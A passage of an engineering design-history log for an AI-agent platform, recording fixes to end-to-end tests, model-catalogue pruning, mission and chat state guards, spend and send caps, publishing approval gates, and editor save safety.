**CI:** a `flows` job in `frontend.yml` installs both stacks, starts `e2e_serve --fresh`, waits on the login endpoint (boot is migrate+seed, not a sleep), runs phone+desktop projects with `video: 'on'`, and uploads `test-results/` + `BUGS.md` for 14 days. Videos are never committed. The reporter writes one `BUGS.md` per run: `test.fail()` entries with their OPEN_WORK reference plus unexpected failures with steps, expected, actual and video name. No flow needed `test.fail()` in the end: all 22 tests (11 per viewport) pass, which also retired the "built, not yet checked" notes for undo and for approval/cost UX in OPEN_WORK. Mobile-app flows (Phase 5) remain out of scope until the app has run on a device.

## H-202-gap-phase3 - Gap register Phase 3: Med and Low rows re-checked, register brought current (2026-12-10)

Files: Backend/docs/APP_FLOW_GAP_REVIEW.md, Backend/docs/GAP_REGISTER_TRIAGE_PLAN.md, Backend/docs/OPEN_WORK.md, DESIGN_HISTORY.md

Phase 3 of GAP_REGISTER_TRIAGE_PLAN, docs side only, on branch feature/gap-phase3 off develop e1cd229: every Med (69) and Low (49) row in APP_FLOW_GAP_REVIEW.md was re-read against this branch's code (named files read, grep evidence, one existing test run: inference.tests.test_quota DoorTests STORAGE_FULL case, OK). No product code changed. High rows untouched (a parallel branch owns the A1/A2/U2 close-out).

End state by an actual count of the status column: Med 6 Fixed (C12 already fixed in G4 fb2ce6a, O3 b8199d9, U6 9c147b0, W7/W8/W9 re-verified), 19 Partly fixed, 44 Still open. Low 3 Fixed (C13 3762287, C19, F15 5000c40), 7 Partly fixed (incl. C14), 39 Still open. So 9 fixed, 26 partly, 83 still open across Med+Low.

Most of the register was accurate; the fixes found were mostly incidental (the 2026-11 team-knowledge work 9c147b0 closed U6 and capped solution capture U10/U12-half; quota codes F15; mission publish cap O3 from the Dec safety fixes b8199d9). The load-bearing remainder flagged in the plan: C11 - delegated workers now inherit lead-turn taint, but the lead turn still recomputes tainted_by from surviving ToolMessages, so curation compaction can still drop the taint inside the lead turn. Other partly-fixed rows name exactly what is left in their status cell; still-open Meds worth folding into area plans first: C10/C17/C18 (chat lifecycle), A12/A18 (share/toolScope), R4/R17 (missions), F12/F13 (quota/trash cost), O4 (dashboard public), I1/I2 (Google credential lifecycle), T6/T8 (send cap race, video poll budget).
## H-203-gap-closeout · The three partly Highs closed: chat echo, share evidence, Settings UI (2026-12-11)

Files: Backend/chat/tools/authoring.py, Backend/chat/tools/agents.py, Backend/chat/tests/test_authoring.py, Backend/chat/tests/test_agent_tools.py, Backend/logs/tests/test_undo_memory_agents.py, Backend/agents/tests/test_agents.py, Backend/core/account_views.py, better-n8n-frontend/src/api/auth.ts, better-n8n-frontend/src/components/settings/AccountData.tsx, better-n8n-frontend/src/components/settings/__tests__/AccountData.test.tsx, better-n8n-frontend/src/pages/Settings.tsx, Backend/docs/APP_FLOW_GAP_REVIEW.md, Backend/docs/GAP_REGISTER_TRIAGE_PLAN.md

**A1 (chat rest).** G5 (H-200) made builder saves echo `updated_at` (409 on mismatch, absent = legacy) and explicitly left the chat door: `update_agent` merged onto the stored config, so unsent fields were safe, but a field the model sent from a stale read (above all `tools`, which replaces the whole set) silently overwrote a newer builder edit — and `search_agents` did not even return the stamp to echo. The tool now **requires** `expected_updated_at`: `search_agents` returns `updated_at`, a successful save returns the new stamp for chaining, and a stale or absent echo refuses with the builder's contract (`status: 409`, current `updated_at`, nothing saved) plus an instruction to re-search and reconcile rather than retry blindly. Required rather than optional is deliberate and differs from the builder door: the builder needed a legacy path for older/mobile clients, whereas this tool's only caller is a model that can re-search and retry, and an optional echo is forgotten exactly when the read is oldest. The mobile builder still omits the echo and rides the API legacy path; that narrower item is noted on the register row, not hidden.

**A2 (evidence close, no design change).** The published-share survival was already the owner's deliberate SET_NULL design (`SharedAgent`: a listing others install from must survive its author's copy); the row stayed "partly" only because that survival was unproven beside the missions force-delete guard. `test_a2_published_share_survives_the_force_delete_of_its_source_agent` now proves both halves through the API door in one flow — refusal without `?force=true` leaves the share pointing at the agent; force-delete removes agent and missions, nulls `subagent`, and the listing stays listed and readable — with the owner decision recorded in the test docstring. The row is Fixed on that evidence.

**U2 (web Settings UI).** G3 shipped the API (`GET /api/auth/account/export/`, password-confirmed `DELETE /api/auth/account/`, `core/account_views.py`); the Settings → Account tab now has an `AccountData` section beside `ChangeEmail`: "Download my data" saves the export JSON as `account-export.json`, and "Delete my account" requires typing DELETE exactly plus the current password where the account has one (both keys travel together, so social-only accounts work with the typed confirmation alone). Success runs the ordinary sign-out cleanup (tokens, query cache, stored account data) and lands on `/login`. No typed-confirmation pattern existed elsewhere (`ConfirmDialog` asks once, untyped), so the typing was added for this irreversible action only. The mobile app's Settings still has no export/delete UI; that leftover is recorded on the register row.

## H-204-flows-runner - First CI flows run: A15 clamp invalidates flow 7's arrange; cold first resume slows flow 3 (2026-12-11)

Files: better-n8n-frontend/tests/e2e/flows/07-stop-during-held-send.spec.ts, better-n8n-frontend/tests/e2e/flows/03-approve-and-edit-before-approve.spec.ts, better-n8n-frontend/tests/e2e/flows/helpers/flows.ts, Backend/docs/FLOW_TESTS_PLAN.md, DESIGN_HISTORY.md

First real runner run of the `flows` job (48727778631): backend boot and install passed, 18 passed / 3 failed. Both failures were in the test harness arrangements, not product bugs - no product code changed.

**Flow 7 (both viewports): the A15 clamp landed between the flows branch and develop.** Git history: the flows branch tip (7c6270c, 2026-12-10 10:38) predates the A15 clamp commit (ca68099, 10:46); the merge to develop (c956cb8) brought both. Under the clamp (`agents/agent/runtime.py::lifted_autonomy`, pinned by `agents/tests/test_autonomy.py::test_a15_a_worker_is_never_wider_than_its_delegator`), a full-autonomy Messenger delegated from a default Ask chat works at ask, so its `message_send` pauses in the approval queue instead of queueing a `PendingSend` hold - the runner trace shows the run reporting `status: paused, waiting_on: [message_send]` and zero held rows for the full 60s poll. Reproduced identically on Windows against develop, so it was never Linux or runner timing. Fix: the spec arranges a Never-ask (`autonomy: 'full'`) chat session over the API (the flow-3 precedent for API arrange) and asserts the mode badge before delegating; the held-send/stop/cancel assertion is unchanged and now passes through the real 20s delivery timer.

**Flow 3 (phone): the first approval-resume in a fresh server process is slow on the runner.** Trace evidence: the arranged run was approved and `resumed: true` at 06:25:05Z, left the live list within seconds, and showed Succeeded - but document search returned no hit for the full 60s poll window, while later resumes in the same process (flows 6, desktop 3) landed in about a second and a local cold-process API repro of the same arrange/approve/write measured 0.8s. The mechanism (cold resume/write path on a shared 2-core runner) is inferred from those timings, not directly observed in a backend log - the job only tails the last 100 log lines. Fix in the harness, not by enlarging assertions blindly: `selectFreshApprovalRow` no longer clicks a hidden phone queue row (it burned its full 10s click timeout); flow 3 now polls the arranged execution to completion before asserting file text (flow 6's shape); and `arrangePausedWeeklyRun` absorbs the cold path once per process with a throwaway warmup cycle (arrange paused, approve over the API into `notes/e2e-warmup.md`, wait completed, trash the file) so the asserted approve step measures the feature, not cold start. The warmup writes a different path, so it cannot satisfy flow 3's file assertion by itself.

Local validation: flows 01/02/03/07 phone and 03/07 desktop plus flow 06 both viewports pass against a fresh `e2e_serve --fresh`; `tsc -b --force` and `npm run lint` clean. Residual risk: if the runner's first-resume latency ever exceeds the warmup completion poll (120s), flow 3 fails in arrange with that poll's message rather than as a silent file miss - raise the warmup budget, do not retry.


## H-205-flows07 - Flow 07 still failed on the runner: the scripted model's agent-id parser, not the arrange (2026-12-11)

Files: Backend/e2e/script.py, Backend/e2e/tests/test_script.py, Backend/docs/FLOW_TESTS_PLAN.md, DESIGN_HISTORY.md

Runner run 48734209033 (after the H-204 fix merged): 20 passed, flow 7 failed at both viewports with Timed out waiting for /api/messaging/holds/?status=held after the full 90s poll, holds empty throughout. The artifacts ruled out the H-204 hypotheses: both error-context snapshots show the Never-ask badge selected, the turn at 1 step / done, and the assistant text I could not find an agent called Messenger. The trace SSE shows search_agents called with query Messenger and the scripted reply immediately after; the agents-list response in the same trace proves Messenger (id 2, active) existed. So no approval pause, no unattended instant send, no expiry race: delegation never started because the scripted model concluded the agent did not exist.

Reproduced locally on Windows against this branch with a fresh e2e_serve --fresh (CI-identical env), flow 7 alone failing identically - so it was never Linux-specific either; an earlier local pass ran against older code whose _agent_summary had no field between agent_id and name. Direct calls proved the product side innocent: chat.tools.agents.search_agents returns the Messenger summary with agent_id 2, and instrumenting the script showed that exact JSON (inside the untrusted_data envelope) reaching _agent_id, which returned None.

The bug, in Backend/e2e/script.py::_agent_id: int(agent.get(agent_id, agent[id])) evaluates the default eagerly, so a summary with agent_id but no id raised KeyError, which the surrounding except swallowed; the regex fallback then required agent_id and name adjacency, which A1s updated_at field (inserted between id and name in _agent_summary) breaks. The unit test passed because its hand-written fixture had the two fields adjacent and never exercised the JSON path. Harness fix only, no product code touched: lazy agent_id/id lookup in the JSON path, and a fallback that takes the last id before the matched name instead of assuming adjacency. The test fixture now mirrors the real _agent_summary shape (verified failing-first before the fix).

Validation: e2e.tests 26 tests pass; flows 03/06/07 at both viewports (8 tests) pass against a fresh e2e_serve --fresh with the CI jobs env (E2E_FLOWS=1, E2E_API_URL/E2E_API_TARGET=http://localhost:8765, e2e settings); tsc -b --force and npm run lint clean. Residual risk: _agent_id fallback is still a heuristic for non-JSON results; if _agent_summary shape changes again, the strengthened fixture (which now pins the real shape including field order) should fail in test_script.py, not silently in CI flows.

## H-206 · Twelfth wave (2026-12-12): a row stays only if it wins on cost, speed or intelligence

Area: model-catalogue  
Files: populate_models.py, llm/catalog_refresh.py, imagine/services/catalog.py, better-n8n-frontend/src/lib/tts.ts, llm/tests/test_seed_catalogue.py, imagine/tests/test_catalog.py, imagine/tests/test_api.py, scripts/seed_improve.py

**The rule (the user's, 2026-12-12):** a model is useless unless it wins on
cost, speed or intelligence, and every major provider stays. Applied as a
Pareto frontier over blended price (3 input : 1 output, from `/v1/models`),
Artificial Analysis output tokens/s and AA Intelligence Index, with near-ties
(10% on price and speed, 1 point of index) counted as ties so noise decides
nothing. `:free` tiers were left out of the comparison: at $0 they "beat"
everything, and the seed keeps no named free row (the free router is the free
tier). Two standing exceptions kept their place: **every major lab keeps its
latest flagship** (the 2026-11-11 frontier-lab rule; so Muse Wonder, Grok 4.7,
Mistral Large 4, Kimi K3.1 Pro, DeepSeek V4.1 Flash, Seed 2.0 Mini and MiMo
Pro UltraSpeed stay although dominated), and **plumbing rows stay**
(`openai/gpt-6-luna` is `IMAGINE_AGENT_MODEL`; Spark 1.3 Contributor is the
judge; Llama 4 Scout the reviewer, OCR and injection model).

Results, OpenRouter: 31 rows retired (Opus 5.5 and Sonnet 5.5 among them --
Gemini 4 Neon and Hydrogen beat each on all three axes), 13 added (GPT-6.3
Astra, GPT-6.2 Sol and Sol Pro, Gemini 4 Neon and Hydrogen, Qwen4 Max and 35B
A3B, MiniMax M4, GLM 5.4, Nemotron 3.5 Super VL -- the fastest row at 339
tok/s -- and three new labs on the frontier: StepFun Step 5, Tencent Hy4 Flash,
Thinking Machines Inkling 2 Mini, whose second generation serves structured
output). Re-priced from live: DeepSeek V4.1 Flash 1017 ($0.006/$0.50 ->
$0.15/$0.60), Kimi K3.1 Pro ($2/$10 -> $0.253/$8.10), GLM 5.3 Flash
($0.0399/$0.0784 -> $0.074/$0.24). OpenAI direct: 6.1 Sol -> 6.2 Sol, 6 Astra
-> 6.3 Astra, Terra added, GPT Image 2.5 -> 2.6. NIM and Ollama untouched (NIM
needs an entitlement test with the production key; none was run).
`SUGGESTED_SUCCESSORS` was also re-chained: 101 hints pointed at rows earlier
waves had already retired, so each now follows its chain to a seeded row.

Media used the AA arenas (image T2I v2.1, video T2V v2.1 with audio, speech)
with the same price/quality frontier. Image: GPT Image 2.6 Sunburst, Nano
Banana 3, FLUX 3.1 Image, MAI-Image-2.7 Flash, Muse Image, plus 2.6 Flare
(speed tier) and Recraft V4.1 Flash V2 (only vector/design model). Video: Wan
3.0, Gemini Omni 1.2 Flash, Hailuo 3 Max, HeyGen Video 1 (cheapest), Wan 3.0
Prime (fast tier); Kling 3.0 Pro had left OpenRouter. Speech: Qwen-Audio-3.1
Plus and Speechify Simba 3.5 join; Gemini Flash-Lite TTS, Grok Voice and
MAI-Voice-2 Flash go. **Gemini 3.8 Flash TTS stays first (the audio default)
although Qwen 3.1 ranks higher**, because it is the top row with a fixed voice
list and OpenRouter refuses a speech call with no voice.

How it was done, for next time: the AA figures were collected by an
`opencode` agent on Muse Ember 1.1 free (zero cost) and spot-checked against
the AA pages; figures it could not find were taken from the leaderboard page's
embedded JSON (`"intelligenceIndex"`). The AA index scale moved since H-145
(Gemma 4 now scores about 4), so compare within one day's pull only.
## H-207 - Engineering standards doc and per-sub-project graphify graphs, adopted from ExamSetu (2026-12-12)

Files: ENGINEERING_STANDARDS.md, CLAUDE.md (Core rules + Engineering standards and codebase graph), .gitignore, Backend/.gitignore, Backend/graphify-out/, better-n8n-frontend/graphify-out/, mobile-native/graphify-out/

The user liked the graphify setup and engineering-standards doc in the ExamSetu project (learning/17_learnings_from_examsetu.md had already studied that project without copying anything) and asked for both here. Adopted as patterns, rewritten for this stack -- no code or private configuration from that project is recorded: ExamSetu NestJS/TypeScript-specific rules became Django/Python and React/TypeScript ones, and its rules that AIAAS already keeps (scoped access as two checks with a 404, atomic commits, one feature at a time with its plan doc) are stated once in ENGINEERING_STANDARDS.md, pointing at the binding Core rules in CLAUDE.md rather than duplicating them. One genuinely new hard rule came across: no schema change without the user's explicit approval of that exact change (explained field by field, effect on existing rows included; a plan approval does not cover it; data-only migrations still named). It is now a Core rule, so it binds even though previous practice made migrations routinely -- soften it here if that proves too strict.

Graphify, per sub-project like ExamSetu per-repo graphs. Each of Backend/, better-n8n-frontend/ and mobile-native/ got a graphify-out/ built with graphify update . (AST, no LLM cost) and labelled with graphify label . --backend=claude-cli: Backend 24,661 nodes / 61,460 edges / 820 communities (graph.json ~26 MB, graph.html the aggregated community view because the graph is over the 5,000-node viz limit), web 3,657 / 10,957 / 159, mobile 3,011 / 13,352 / 85. Verified by query in each (Backend god nodes: SubAgent, Document, ExecutionLog, tool() -- the one-door abstractions). Sharing follows ExamSetu frontend, not its backend: graph.json, GRAPH_REPORT.md, graph.html and .graphify_labels.json are committed in the same change as code changes; cache/, manifest.json, .graphify_root, .graphify_python, cost and temp files are gitignored. Two traps found while wiring this: a root .gitignore pattern containing a slash anchors to the root, so the patterns need a **/ prefix to reach each sub-project; and Backend/.gitignore *.json (data dumps) silently swallowed Backend/graphify-out/graph.json, so the two shared JSON files are excepted there beside the recordings/catalogue exceptions. Doc coverage in these first graphs is shallow (headings and explicit references), so docs and this file remain grep/CLAUDE.md territory until a /graphify semantic rebuild is worth its cost. Refresh rule, in CLAUDE.md: query the graph first for codebase questions, run graphify update . after modifying code.

## H-208 · Chat delete stops its work; mission states are guarded; the outbound cap is reserved (2026-12-12)

Files: Backend/chat/views.py (`stop_chat_work`, `live_run_count`, `ChatSessionViewSet.perform_destroy`, `live`), Backend/missions/service.py (`TRANSITIONS`, `act`, `stop_run`), Backend/missions/sweep.py (`_record_launch`, `_release`, `sweep`), Backend/chat/commands/views.py (`mission_action`), Backend/chat/commands/missions.py (`_mission_action`), Backend/core/safety/outbound.py (`reserve`, `release`, `check`), Backend/core/models.py (`OutboundSlot`), Backend/core/migrations/0020_outboundslot.py, Backend/chat/tools/talk.py, Backend/chat/tools/google/gmail.py, better-n8n-frontend/src/features/chat/components/StandaloneChat.tsx, mobile-native/app/(tabs)/chat/index.tsx, mobile-native/app/(tabs)/chat/[id].tsx

Three gaps from the app-flow review (C10, R4, R17, T6), decided by the owner.

**Deleting a chat stops what runs in it first (C10).** Delete used to purge attachments and delete the row, leaving the live turn and its delegated runs spending and writing files. `perform_destroy` now cancels the live turn the way Stop does, stops every run the chat started through the Stop door, withdraws their pending approvals, drops the chat's checkpoints, and only then deletes. The person is warned before: `GET /api/chat/sessions/{id}/live/` returns `live_runs` (the live turn plus live delegated runs), and the web and mobile confirms say "This chat has N tasks running. Deleting it will stop them."

**Mission actions are guarded by state (R4, R17).** `missions/service.py::act` is the one door for pause, resume and cancel, used by the HTTP route and `/goal`. Allowed: pause from active or waiting, resume from paused, cancel from active, waiting or paused. Waiting is included in pause and cancel so a mission waiting on an event can still be cancelled (a deviation from the owner's wording, noted here). Finished missions (done, failed, cancelled) answer 409, so a cancelled mission cannot be resumed. Each change is one conditional UPDATE. Cancel clears `current_execution_id` before it stops the run, so the sweep cannot settle a cancelled mission as paused; it stops the run through `cancel_agent_run` and withdraws its pending HITL requests even when the run is on another process. Resume forgets a run id that already ended. A launch whose claim was cancelled while it was starting stops the new run (`_record_launch` returns False).

**The daily send cap is reserved, not checked (T6).** The old check counted completed `AgentStep`s and then sent, so concurrent runs at cap-1 all passed. `outbound.reserve` now runs the content check and inserts an `OutboundSlot` inside one transaction, after a `select_for_update` on the account row, so reservations for one account serialise. A send that fails at once releases its slot. Consequences, accepted: a slot is kept for a queued send that is later cancelled or fails in the send window (the same as before, when the queued send's step counted); slots are not purged yet (a cleanup can follow); sends made in the 24 h before this migration are not counted, so the cap can be exceeded once after deploy by up to the day's sends. Calendar invites still use the read-only `check`, as before.

Tests: `chat/tests/test_chat_delete_stops.py`, `missions/tests/test_mission_actions.py`, `core/tests/test_outbound_cap.py` (including real threads racing at cap-1), `core/tests/test_content_policy.py` (cap counts now read slots).
## H-209 · Imagine spend in the ledger, daily caps, and a video that is still rendering is not failed (2026-12-12)

Files: Backend/imagine/spend.py, Backend/imagine/services/dispatcher.py, Backend/imagine/services/video_poll.py, Backend/imagine/tasks.py, Backend/imagine/services/openrouter.py, Backend/imagine/models.py, Backend/chat/tools/media.py, Backend/logs/costs.py, Backend/logs/models.py, Backend/logs/queries.py, Backend/logs/views.py, Backend/logs/urls.py, Backend/logs/serializers.py, Backend/workflow_backend/settings/base.py, Backend/docs/APP_FLOW_GAP_REVIEW.md (O6, T8), Backend/docs/API.md, CLAUDE.md, Backend/.env.example

**O6. Imagine spend was in no ledger and under no cap.** Each generation's cost sat only in `generation.metadata`, so the usage figures and the caps could not see it. Every generation (image, video, audio, and the chat image tool) now writes one `logs.CostEntry` row keyed by `imagine:<generation id>` (`imagine/spend.py::record_generation`). The row is written twice: a reservation when the call is made, with the estimate, and a settlement when the outcome is known, with the provider's reported cost. A call with no reported cost keeps its estimate, because an unpriced call is estimated, never free. A failed call that reached the provider keeps its charge and is flagged `failed`. A refusal that never reached the provider (content policy, no credential, over cap) writes no row. The reservation is what stops a burst of requests all passing the cap before any of them settles.

Caps are checked before the call by `check_caps`: `IMAGINE_DAILY_IMAGES` (50), `IMAGINE_DAILY_VIDEOS` (5), `IMAGINE_DAILY_AUDIO` (30), and `IMAGINE_DAILY_RUPEES` (500) for total Imagine spend per day. The rupee check adds the next call's estimate, so a cap of 500 does not admit a call that takes the day to 503. Blank or -1 means unlimited; 0 means none allowed. Counts are calls, not successes. The chat image tool draws on the same allowance (`chat/tools/media.py::_prepare`). A refusal is a failed generation whose `error_message` is a sentence for the user, or a tool error the model reads; it is never a 500. The day is the UTC day, as the scanned-PDF cap's is.

Decision: one rupee cap for all Imagine kinds together, not one per kind. The owner's settings list named one rupee setting. Estimates per call (USD: image 0.04, video 0.50, audio 0.05) are blast-radius figures, not price-list figures. Video and audio are rough middles of their catalogue prices.

**T8. A video the provider was still rendering was marked failed.** The Celery task and the sweep both gave up at their fast budget (20 polls), while the provider kept rendering and billing the job. Nothing polled a failed row again, so a finished video was never collected. The user saw "failed", retried, and paid twice. A job past the fast budget now moves to `rendering`, a new status shown as "Still rendering" (not as a failure). The sweep polls `rendering` jobs with backoff (60 s, 120 s, 240 s, then 300 s held) using `next_poll_at`. A job is failed only when the provider says it failed, or when `VIDEO_MAX_RENDER_MINUTES` (120) has passed since submission. A late finish is still collected, and its reported cost is settled in the ledger. The Celery task hands over to the same `keep_waiting` decision when its retries run out, so Celery and sweep cannot disagree.

**Usage tables.** `GET /api/logs/usage/?days=` (`logs/queries.py::usage_summary`) sums three sources, one GROUP BY each: chat replies, agent model calls, and the media ledger. It returns calls, tokens, media counts, cost in ₹ and $, and failed attempts with their cost, by model and by day. The model table is capped at 50 rows, costliest first, and says when it was cut. Failed attempts are: chat replies flagged `metadata.failed`, model calls of runs that ended `failed`, and media rows flagged `failed`. The Usage table is in Settings, billing tab, under the spend summary.

**Not done.** Chat-side failed image calls (the tool raises before the ledger write) are not counted as failed attempts; that is a known gap, not an oversight. Legacy ledger rows (before `amount_usd`) show ₹ but no $.

## H-210 · Outward dashboards need a person; one URL per published page (O4, O7; 2026-12-12)

Files: Backend/chat/tools/dashboards.py, Backend/chat/tools/permissions.py, Backend/chat/turn/reviewer.py, Backend/chat/tools/publish.py, Backend/agents/grants.py, Backend/inference/pages.py, Backend/inference/models.py, Backend/inference/migrations/0029_published_page_source_key.py, Backend/inference/page_views.py, Backend/chat/tests/test_outward_gates.py, Backend/inference/tests/test_stable_urls.py, Backend/inference/tests/test_published_pages.py, better-n8n-frontend/src/components/files/ShareDialog.tsx

**Public needs a person, by arguments, not by name.** `save_dashboard` is reversible, so it cannot be `sensitive` without asking on every save. A dashboard saved `public` is readable with no account, so the gate is on the argument: `permissions.needs_person_for_args` is true for `visibility=public`, and `default_policy`/`unattended_policy` pause on it (a remembered "always allow" still stops the prompt). The auto-mode reviewer's `rule_allow` now takes the args, so the "can be undone, run it" rule does not run a public save. An unattended caller (trigger, orchestrator, mission) is refused `public` in the tool itself, because a run nobody watches cannot be asked. It may save link or platform (there is no separate private level; platform is the non-public default). `publish_page` already paused on every publish (`sensitive=True`); its own copy of the unattended set left out `mission`, so it now imports `agents/grants.py::UNATTENDED_CALLERS`.

**One URL per published page.** `publish()` used to mint a new slug and row on every call, so a republish left the old link serving a stale copy. Now the same source updates its one live row in place: `PublishedPage.source_key` is `file:<document_id>` for a file (renaming keeps the link) and `<kind>:<title casefold>` for a report or html page. The slug is kept, the old file snapshot is deleted, and the quota is charged only for growth. A withdrawn row is not reopened, so withdrawing still stops the link for good. A `link` slug gets `secrets.token_urlsafe(16)` so it cannot be guessed from the title; public and platform slugs stay readable and unique. Rows made before this change have a blank key: they keep their URL and keep working, and their first republish makes one new URL.

Not done, on purpose: no history of previous snapshots (replacing is cheaper than a history table, and nothing asked for it); no backfill of `source_key` on old rows; the same title in one account is one page, so two different reports with the same title will share a URL. The API response stays 201 on a republish to keep the contract unchanged.

## H-211 · Spend caps: unlimited is null, a watched run asks before it spends past its cap, ledger failures are parked (2026-12-12)

Files: Backend/agents/spend.py (`AgentSpendGuard`, `run_rupees`, `agent_rupees_this_month`, `make_hit`, `SpendCapHit`), Backend/agents/agent/spend_cap.py (`decide`, `parse_cap`), Backend/agents/agent/runtime.py (`check_guardrails`, `spend_cap_of`, `SpendCapStopped`, `_tell_owner_spend_capped`), Backend/chat/turn/agent.py (`_spend_gate`, `SPEND_STOP_KEY`, `TurnContext.spend_guard`), Backend/agents/agent/stream.py (`_spend_cap_requested`), Backend/agents/views/hitl.py, Backend/agents/views/runs.py, Backend/agents/config.py (`spendCapRupees` allow_null), Backend/agents/migrations/0030_spend_cap_zero_is_unlimited_to_null.py, Backend/logs/costs.py (`record`, `_write`, `_park`), Backend/logs/models.py (`ExecutionLog.unrecorded_rupees`, `CostEntry.status`), Backend/logs/migrations/0029_costentry_status_executionlog_unrecorded_rupees.py, Backend/chat/tools/media.py (`BilledFailure`, `_generate`, `generate_image`), Backend/eval/models.py (`default_sweep_ceiling`, `EvalSuite.max_cost_rupees`), Backend/eval/migrations/0009_alter_evalsuite_max_cost_rupees.py, Backend/eval/runner.py (`SweepSpendGuard`, `_run_case`), Backend/workflow_backend/settings/base.py (`EVAL_SWEEP_DEFAULT_MAX_RUPEES`), Backend/chat/tools/agents.py (worker share), better-n8n-frontend/src/pages/AgentBuilder.tsx, mobile-native/src/features/builder/screens/Run.tsx

**A cap is a number or unlimited, and `0` means nothing may be spent.** The cap was tested for truth, so `0` meant unlimited, and the builder said "per month" beside a value that did the opposite. Now `null` is unlimited, `0` is a real cap, and the migration writes `null` into every agent whose cap was `0` or missing, so no agent that ran unlimited is capped by the change. The builder has an Unlimited toggle; mobile has a "No spend cap" switch.

**An attended run that reaches its cap asks, it does not just fail.** The cap is checked before every model call, not only before the run (the cap-before-the-run check still refuses unattended runs). When someone is watching, the graph pauses at `interrupt()` with the spend-cap call id `spend-cap:<turn>`, and the pause is the same Inbox row an approval makes, so the reminder ladder and the queue need no second path. The person's answer goes through `agents/agent/spend_cap.decide`: approve saves the new cap through `AgentSerializer` (the one save path) before the run resumes, and a cap that does not cover what is already spent is refused with the row left open; reject records the refusal and the run stops with the cap sentence, closed as failed. An unwatched run (schedule, webhook, mission, a worker of an unwatched chat) is refused, and its owner is notified with the agent's page to raise the cap from. The suggested new cap is double the current one, and always above what is spent.

**Mid-run spend is read live.** `AgentSpendGuard` counts the run's own turns and ledger rows while it is still in flight (`run_rupees`), because `ExecutionLog.cost_usd` is only rolled up at close. The run's own closed rows are left out of the month sum, so a paused and resumed run is never charged twice for one turn.

**A failed ledger write is parked, not dropped (T7).** `logs/costs.py::record` tries the write twice. If both fail, the amount goes onto the run (`ExecutionLog.unrecorded_rupees`), which `aggregate_rupees` and `run_rupees` both sum, and it is logged at ERROR. A parked amount is not re-filed later, so a step that resumes and succeeds after a parked failure can count twice: over-counting stops a run early, under-counting lets it overspend, and only the first is acceptable.

**A billed image that then fails is still a charge (O5).** Once the provider has answered, the call is billed, so a decode, label or save failure records a `status='failed'` ledger row (`CostEntry.status`, excluded from the rolled-kind exclusion so it counts), and the model is told "Do not retry automatically; tell the user." A provider error with no charge records nothing.

**An eval sweep has a ceiling that is never unlimited by default (E3).** A new suite starts at `EVAL_SWEEP_DEFAULT_MAX_RUPEES` (200); null is an explicit opt-in. The ceiling is checked before each case and before every model call inside a case (`SweepSpendGuard`), counting closed sweep spend plus what this user's in-flight eval runs have spent since the sweep began. The migration gives existing unlimited suites the default too, which is a behaviour change for any sweep that relied on no ceiling; the owner can set null again.

Known gaps, left open: the context-curation fold is not counted until the run closes (a real model call, written to the run only at close), so a run can overshoot a cap by one fold. The sweep guard counts every in-flight eval run of the user since the sweep started, which is conservative when two sweeps overlap. A parked amount is never re-filed, as above.

Tests: `agents/tests/test_spend_caps.py`, `logs/tests/test_ledger.py::FailedLedgerWriteTests`, `chat/tests/test_media.py::BilledFailureTests`, `eval/tests/test_sweep_ceiling.py`, and the two `SpendCapTests` in `agents/tests/test_agent_runtime.py` that encoded zero-is-unlimited.


## H-212 · No lost work: editors, office files, inbound and sweeps (2026-12-12)

**Files:** `better-n8n-frontend/src/api/client.ts` (`keepaliveRequest`), `better-n8n-frontend/src/api/documents.ts`, `better-n8n-frontend/src/components/apps/useEditorSafety.ts`, `better-n8n-frontend/src/components/apps/{SheetEditor,OfficeEditors,TipTapEditor,EditorChrome,TextEditors}.tsx`, `better-n8n-frontend/src/hooks/useTextFile.ts`, `Backend/inference/vfs.py` (`read_binary_versioned`, `write_binary(expected_version)`, `_replace_in_place`), `Backend/chat/tools/office.py` (`edit_workbook`), `Backend/inference/drafts.py` (`sweep_orphaned_drafts`), `Backend/inference/tasks.py`, `Backend/agents/scheduler.py`, `Backend/workflow_backend/settings/base.py`, `Backend/inference/views.py` (`document_share`), `Backend/messaging/models.py` + `views.py` + migration 0005, `Backend/workspaces/views.py`, `Backend/eval/supervision.py`, `Backend/eval/runner.py`, `Backend/eval/views.py`, `Backend/eval/recovery.py`, `Backend/chat/views.py`, `Backend/chat/serializers.py`.

The owner's rule is no lost work, so every write path now either lands, says why it did not, or keeps the other version. Decisions:

- **Closing the tab keeps the last edit (F1).** Pending edits go out as `fetch` keepalive saves on hide and pagehide (one flush per second, so hide and pagehide do not double-send). Closing warns while an edit or save is pending. The browser caps all keepalive bodies at 64 KB, so a bigger body falls back to axios, and a very large workbook can still lose its last autosave on close; the warning is the mitigation.
- **Returning to a file re-checks it (F3).** On focus or tab return, an editor with nothing pending compares `updated_at` (instant compare, so `Z` and `+00:00` agree) and reloads a file changed elsewhere. With edits pending, the next save meets the server's 412 and the banner offers "Load newer version" or "Keep mine as a copy". The copy is made first and the saved file loads after, so nothing is overwritten. The stale check stays **412** (If-Match), as the other document saves do; the brief said 409, but changing it would have moved four endpoints and the mobile app for no gain.
- **Two writers of one workbook (F7).** `read_binary_versioned` returns the `updated_at` read with the bytes; `write_binary(expected_version=...)` checks it under the name lock, so the second writer from the same read is refused with "changed since you read it". Blind renders that overwrite (`render_*` with `overwrite=true`) still keep the replaced file as a version.
- **Orphaned drafts render (F8).** A restart drops the in-process render task, so `sweep_orphaned_drafts` (beat `inference.sweep_pending_drafts`, `DRAFT_SWEEP_SECONDS`, default 300) renders every quiet stored draft; the search index then stops holding pre-edit text.
- **An unrenderable draft blocks an agent overwrite (F9).** If the draft still exists after the render attempt, `_replace_in_place` refuses; `replace_bytes` would have cleared it. Nothing is written until the draft renders or the person saves.
- **A share is marked only after its copy (T3).** The view no longer flips `sharing_mode`; `tasks.share_document` does, after the platform copy is saved (added or already there). A failed copy leaves the file private, so re-sharing works. A file still pending or processing is refused with 409, because its copy would be empty. Edits still do not refresh the platform copy (not in this change).
- **Slack retries are stored once (T5).** `InboundMessage.provider_id` plus a partial unique constraint on `(account, channel, provider_id)`. Slack's `event_id` is the same on every retry (`X-Slack-Retry-Num` only says it is a retry); Telegram, WhatsApp and SMS ids are used too. A duplicate is acknowledged with 200 so Slack stops retrying.
- **The job hook is idempotent (T9).** `_finish_job` locks the row and transitions only a `running` job; a repeat delivery returns with no waiter launched and the first result kept.
- **A review cannot complete a running sweep (E5).** `recompute(run, sweep_done=...)`: while a run is `running`, only the sweep's own finish completes it; a review mid-sweep moves the counts only.
